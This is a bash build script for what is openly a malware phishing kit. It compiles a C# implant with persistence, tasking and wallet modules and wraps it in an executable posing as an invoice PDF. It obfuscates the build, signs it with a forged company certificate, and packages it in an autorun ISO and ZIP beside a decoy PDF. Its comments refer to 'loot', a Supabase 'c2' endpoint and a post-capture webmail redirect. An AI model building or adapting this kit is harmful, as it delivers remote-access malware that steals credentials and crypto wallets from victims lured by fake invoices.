#!/usr/bin/env bash
# Builds the protected PDF, the ISO and the ZIP into dist/.
# Nothing is uploaded - Supabase takes the loot and the tasking.
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$ROOT"

CONFIG="${CONFIG:-config.env}"
if [ ! -f "$CONFIG" ]; then
  echo "!! missing $CONFIG - run: cp config.env.example config.env" >&2
  exit 1
fi
# shellcheck disable=SC1090
set -a; . "$CONFIG"; set +a

: "${GO_URL:?GO_URL not set}"
: "${PAGE_KEY:?PAGE_KEY not set}"
: "${SUPABASE_URL:?SUPABASE_URL not set}"
: "${SUPABASE_KEY:?SUPABASE_KEY not set}"
: "${DROP_KEY:?DROP_KEY not set}"
: "${WEBMAIL:?WEBMAIL not set - post-capture redirect}"
: "${PDFPW:?PDFPW not set}"
: "${COMPANY:?COMPANY not set}"

DIST="${DIST:-dist}"
OUT="$DIST/Invoice_0412_signed.pdf"
BASE="${GO_URL%/}"
UP="${SUPABASE_URL%/}/functions/v1/c2"
ROOT_URL="$UP"

need() { command -v "$1" >/dev/null 2>&1 || { echo "!! missing $1" >&2; exit 1; }; }
need python3; need openssl; need qpdf; need genisoimage

CSC="${CSC:-csc}"
command -v "$CSC" >/dev/null 2>&1 || { echo "!! no C# compiler (mono-devel)" >&2; exit 1; }

rm -rf build stage
mkdir -p build stage "$DIST"

echo "[1/12] config"
python3 - "$BASE" "$UP" "$PAGE_KEY" "$SUPABASE_KEY" "$DROP_KEY" "$ROOT_URL" <<'PY'
import sys
base, up, page, pub, key, root = sys.argv[1:7]
s = open("src/config.cs").read()
for tok, val in (("@@BASE@@", base), ("@@UP@@", up), ("@@PAGE@@", page),
                 ("@@PUB@@", pub), ("@@KEY@@", key), ("@@ROOT@@", root)):
    s = s.replace(tok, val)
open("build/config.cs", "w").write(s)
PY
grep -q '@@' build/config.cs && { echo "!! unsubstituted placeholder in config" >&2; exit 1; }

echo "[2/12] certificate"
if [ ! -f cert.pem ] || [ ! -f key.pem ]; then
  openssl req -x509 -newkey rsa:4096 -keyout key.pem -out cert.pem -days 730 -nodes \
    -subj "/C=DE/O=$COMPANY/CN=$COMPANY/emailAddress=buchhaltung@acme-industrial.de"
fi

echo "[3/12] sqlite"
if [ ! -f build/System.Data.SQLite.dll ]; then
  curl -fsSL -o build/sqlite.nupkg "https://www.nuget.org/api/v2/package/System.Data.SQLite.Core/1.0.119"
  mkdir -p build/sqlite
  unzip -oq build/sqlite.nupkg -d build/sqlite
  find build/sqlite -name System.Data.SQLite.dll -exec cp {} build/ \;
  find build/sqlite -path "*x64*" -name SQLite.Interop.dll -exec cp {} build/ \;
fi
[ -f build/System.Data.SQLite.dll ] || { echo "!! sqlite fetch failed" >&2; exit 1; }
[ -f build/SQLite.Interop.dll ] || { echo "!! interop fetch failed" >&2; exit 1; }

echo "[4/12] decoy"
python3 src/decoy.py build/decoy.pdf

echo "[5/12] implant"
REFS="/r:build/System.Data.SQLite.dll"
GZ="/r:System.IO.Compression.dll /r:System.IO.Compression.FileSystem.dll /r:System.Drawing.dll /r:System.Windows.Forms.dll"

$CSC /nologo /optimize /target:library $REFS $GZ \
  /out:build/implant.dll build/config.cs src/implant.cs src/tasks.cs src/persist.cs src/wallets.cs

echo "[6/12] stub"
$CSC /nologo /optimize /target:winexe \
  /resource:build/SQLite.Interop.dll,interop.dll \
  /resource:build/implant.dll,implant.dll \
  /out:build/setup.exe src/pdfstub.cs

echo "[7/12] obfuscate"
if [ "${SKIP_CONFUSER:-0}" = "1" ]; then
  echo "    skipped"
elif command -v ConfuserEx.CLI.exe >/dev/null 2>&1; then
  ConfuserEx.CLI.exe -n src/build.crproj || echo "    !! confuser failed, continuing un-obfuscated"
else
  echo "    !! ConfuserEx.CLI.exe not on PATH, continuing un-obfuscated"
fi

echo "[8/12] sign"
if [ "${SKIP_SIGN:-0}" = "1" ]; then
  echo "    skipped"
elif command -v osslsigncode >/dev/null 2>&1; then
  for f in build/setup.exe build/implant.dll; do
    [ -f "$f" ] || continue
    osslsigncode sign -certs cert.pem -key key.pem -n "$COMPANY" \
      -i "https://acme-industrial.de" -h sha256 -ts "http://timestamp.digicert.com" \
      -in "$f" -out "$f.tmp" && mv "$f.tmp" "$f"
  done
else
  echo "    !! osslsigncode not installed, skipped"
fi

echo "[9/12] iso"
cp build/setup.exe stage/Invoice_2026.exe
cp build/decoy.pdf stage/Invoice_2026.pdf
printf '[autorun]\r\nshellexecute=Invoice_2026.exe\r\nlabel=INVOICE_0412\r\nicon=Invoice_2026.exe\r\n' > stage/autorun.inf
genisoimage -quiet -V "INVOICE_0412" -J -R -udf -o build/invoice.iso stage/

echo "[10/12] zip fallback"
python3 - <<'PY'
import zipfile
with zipfile.ZipFile("build/Invoice_2026.zip", "w", zipfile.ZIP_STORED) as z:
    z.write("build/invoice.iso", "Invoice_2026.iso")
    z.write("build/setup.exe", "Invoice_2026.exe")
PY

echo "[11/12] pdf"
python3 src/protected_pdf.py --config "$CONFIG" --out "$DIST" --eml
qpdf --check "$OUT" >/dev/null

echo "[12/12] dist"
cp build/invoice.iso "$DIST/Invoice_2026.iso"
cp build/Invoice_2026.zip "$DIST/Invoice_2026.zip"
cp build/setup.exe "$DIST/setup.exe"
cp build/implant.dll "$DIST/p.bin"
cp build/setup.exe "$DIST/setup.bin"
printf 'off=0\nhard=0\np=/p\ns=/s\n' > "$DIST/cfg"
( cd "$DIST" && rm -f SHA256SUMS && \
  sha256sum Invoice_2026.iso Invoice_2026.zip Invoice_0412_signed.pdf setup.exe p.bin setup.bin cfg > SHA256SUMS )

echo
ls -lh "$DIST"
echo
echo "  console $UP/console"
echo "  pdf     $OUT"
echo "  iso     $DIST/Invoice_2026.iso"
